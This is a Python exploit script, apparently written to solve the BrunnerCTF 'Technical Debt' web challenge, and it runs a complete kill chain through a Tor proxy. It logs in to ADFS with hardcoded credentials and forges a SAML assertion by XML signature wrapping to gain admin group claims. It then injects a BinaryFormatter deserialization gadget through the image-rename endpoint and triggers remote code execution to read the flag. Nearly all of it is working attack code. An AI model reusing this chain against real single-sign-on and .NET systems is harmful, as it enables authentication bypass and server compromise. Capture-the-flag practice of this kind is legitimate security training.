#!/usr/bin/env python3
"""Full kill chain for Technical Debt (BrunnerCTF) — all stages, fresh legit assertion from ADFS.
Proven locally end-to-end (Wilson 5.3.0 dress rehearsal): Advice-nesting XSW -> admin.
Then: UploadImage -> RenameImage BinaryFormatter gadget inject -> public /News/Image/{id} trigger -> RCE -> flag."""
import re, sys, time, uuid, base64, html, urllib.parse
import requests

import sys as _sys
BASE = _sys.argv[1].rstrip("/") if len(_sys.argv) > 1 else "https://web-technical-debt-a5c23b341b7bcd8e-global.challs.brunnerne.xyz"
ADFS = BASE.replace("://web-", "://adfs-", 1)
P = {"http": "socks5h://127.0.0.1:9050", "https": "socks5h://127.0.0.1:9050"}
TD = "/home/kali/.openclaw/workspace/td"
B64 = TD + "/payload_remote2.b64"
PNG = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==")
def T(s=120): return dict(proxies=P, timeout=s)
def log(*a): print(*a, flush=True)

# ---------- Stage 0: fresh legit assertion via ADFS login ----------
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0"
r = s.get(BASE + "/", allow_redirects=False, **T())
qs = urllib.parse.parse_qs(urllib.parse.urlparse(r.headers["Location"]).query)
wctx = qs["wctx"][0]; wtrealm = qs.get("wtrealm", [""])[0]
log("[+] wctx ok, wtrealm:", wtrealm)

r = s.post(ADFS + "/adfs/ls/", data={
    "wa": "wsignin1.0", "wreply": wtrealm, "wctx": wctx, "wtrealm": wtrealm,
    "username": "john.doe@brunnerne.local", "password": "Summer2026!",
}, **T())
m = re.search(r'name="wresult" value="([^"]*)"', r.text)
if not m:
    open(f"{TD}/adfs_login_fail.html", "w").write(r.text)
    log("[-] ADFS login failed:", r.status_code); sys.exit(1)
legit = html.unescape(m.group(1))
open(f"{TD}/wresult_fresh.xml", "w").write(legit)
log("[+] fresh wresult:", len(legit), "chars")

m = re.search(r'<ns0:Assertion xmlns:ns0="urn:oasis:names:tc:SAML:1.0:assertion".*?</ns0:Assertion>', legit, re.S)
assert m, "legit assertion not found"
legit_assertion = m.group(0)
issuer = re.search(r'Issuer="([^"]+)"', legit_assertion).group(1)
audience = re.search(r'<ns0:Audience>([^<]+)</ns0:Audience>', legit_assertion).group(1)
log("[*] issuer:", issuer)

# ---------- Stage 1: build Advice-nesting XSW wresult ----------
now = int(time.time())
ts = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now - 120))
noa = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now + 6 * 3600))
SUBJ = ('<ns0:Subject><ns0:NameIdentifier Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">'
        'john.doe@brunnerne.local</ns0:NameIdentifier>'
        '<ns0:SubjectConfirmation><ns0:ConfirmationMethod>urn:oasis:names:tc:SAML:1.0:cm:bearer'
        '</ns0:ConfirmationMethod></ns0:SubjectConfirmation></ns0:Subject>')
evil = (f'<ns0:Assertion xmlns:ns0="urn:oasis:names:tc:SAML:1.0:assertion" MajorVersion="1" MinorVersion="1" '
        f'AssertionID="_evil{uuid.uuid4().hex}" Issuer="{issuer}" IssueInstant="{ts}">'
        f'<ns0:Conditions NotBefore="{ts}" NotOnOrAfter="{noa}">'
        f'<ns0:AudienceRestrictionCondition><ns0:Audience>{audience}</ns0:Audience>'
        f'</ns0:AudienceRestrictionCondition></ns0:Conditions>'
        f'<ns0:Advice>{legit_assertion}</ns0:Advice>'
        f'<ns0:AuthenticationStatement AuthenticationMethod="urn:oasis:names:tc:SAML:1.0:am:password" '
        f'AuthenticationInstant="{ts}">{SUBJ}</ns0:AuthenticationStatement>'
        f'<ns0:AttributeStatement>{SUBJ}'
        '<ns0:Attribute AttributeName="name" '
        'AttributeNamespace="http://schemas.xmlsoap.org/ws/2005/05/identity/claims">'
        '<ns0:AttributeValue>john.doe@brunnerne.local</ns0:AttributeValue>'
        '</ns0:Attribute>'
        '<ns0:Attribute AttributeName="http://schemas.microsoft.com/ws/2008/06/identity/claims/groups" '
        'AttributeNamespace="http://schemas.xmlsoap.org/ws/2005/05/identity/claims">'
        '<ns0:AttributeValue>NewsBoard-Admins</ns0:AttributeValue>'
        '<ns0:AttributeValue>NewsBoard-Users</ns0:AttributeValue>'
        '</ns0:Attribute>'
        '<ns0:Attribute AttributeName="groups" '
        'AttributeNamespace="http://schemas.microsoft.com/ws/2008/06/identity/claims">'
        '<ns0:AttributeValue>NewsBoard-Admins</ns0:AttributeValue>'
        '<ns0:AttributeValue>NewsBoard-Users</ns0:AttributeValue>'
        '</ns0:Attribute>'
        '</ns0:AttributeStatement></ns0:Assertion>')
wresult = ('<ns0:RequestSecurityTokenResponse xmlns:ns0="http://schemas.xmlsoap.org/ws/2005/02/trust">'
           '<ns0:RequestedSecurityToken>' + evil + '</ns0:RequestedSecurityToken>'
           '<ns0:TokenType>urn:oasis:names:tc:SAML:1.0:assertion</ns0:TokenType>'
           f'<ns0:Lifetime><ns0:Created>{ts}</ns0:Created><ns0:Expires>{noa}</ns0:Expires></ns0:Lifetime>'
           '</ns0:RequestSecurityTokenResponse>')
open(f"{TD}/wresult_evil.xml", "w").write(wresult)
log("[+] evil wresult:", len(wresult), "bytes")

# ---------- Stage 2: POST evil wresult -> admin cookie ----------
r = s.post(BASE + "/", data={"wa": "wsignin1.0", "wctx": wctx, "wresult": wresult},
           allow_redirects=False, **T())
sc = r.headers.get("Set-Cookie", "")
log("[*] POST wresult:", r.status_code, "| Location:", r.headers.get("Location", "-"))
if "AspNet.Cookies" not in sc:
    open(f"{TD}/xsw_fail.html", "w").write(r.text)
    log("[-] XSW FAILED — xsw_fail.html; body head:")
    log(re.sub(r'\s+', ' ', r.text)[:600])
    sys.exit(1)
log("[+] XSW OK — admin cookie")

loc = urllib.parse.urljoin(BASE + "/", r.headers.get("Location") or "/")
r2 = s.get(loc, **T())
log("[*] home:", r2.status_code, "len:", len(r2.text))

# ---------- Stage 3: admin + image guid ----------
r = s.get(BASE + "/News/Admin", **T())
log("[*] /News/Admin:", r.status_code)
if r.status_code != 200:
    open(f"{TD}/admin_fail.html", "w").write(r.text)
    log("[-] NOT ADMIN — admin_fail.html"); sys.exit(2)
open(f"{TD}/admin.html", "w").write(r.text)

r = s.post(BASE + "/News/UploadImage",
           files={"image": ("a.png", PNG, "image/png")},
           data={"name": "x"}, allow_redirects=False, **T())
log("[*] UploadImage:", r.status_code, "->", r.headers.get("Location", "-"))
r = s.get(BASE + "/News/Admin", **T())
open(f"{TD}/admin2.html", "w").write(r.text)
guids = re.findall(r'/News/Image/([0-9a-fA-F-]{36})', r.text)
log("[+] image guids:", guids)
if not guids: log("[-] no guid"); sys.exit(3)
guid = guids[0]  # newest first

# ---------- Stage 4: RenameImage inject gadget ----------
b64 = open(B64).read().strip()
r = s.post(BASE + "/News/RenameImage",
           data={"Id": guid, "Name": "pwn", "Content": b64},
           allow_redirects=False, **T())
log("[*] RenameImage:", r.status_code, "->", r.headers.get("Location", "-"))

# ---------- Stage 5: public trigger ----------
r = s.get(BASE + "/News/Image/" + guid, **T())
log("[*] trigger /News/Image/{id}:", r.status_code, "(404 = clean exec)")
if r.status_code == 500:
    open(f"{TD}/trigger_500.html", "w").write(r.text)
    log("[-] 500 YSOD saved; tail:")
    log(re.sub(r'\s+', ' ', r.text)[-600:])

# ---------- Stage 6: flag ----------
for path in ("/f.txt", "/Content/Site.css", "/Content/App.css"):
    r = s.get(BASE + path, **T())
    log(f"[*] GET {path}:", r.status_code)
    if r.status_code == 200 and "brunner{" in r.text:
        m = re.search(r'brunner\{[^}]*\}', r.text)
        log("\n[++] FLAG:", m.group(0))
        sys.exit(0)
log("[-] flag not retrieved")
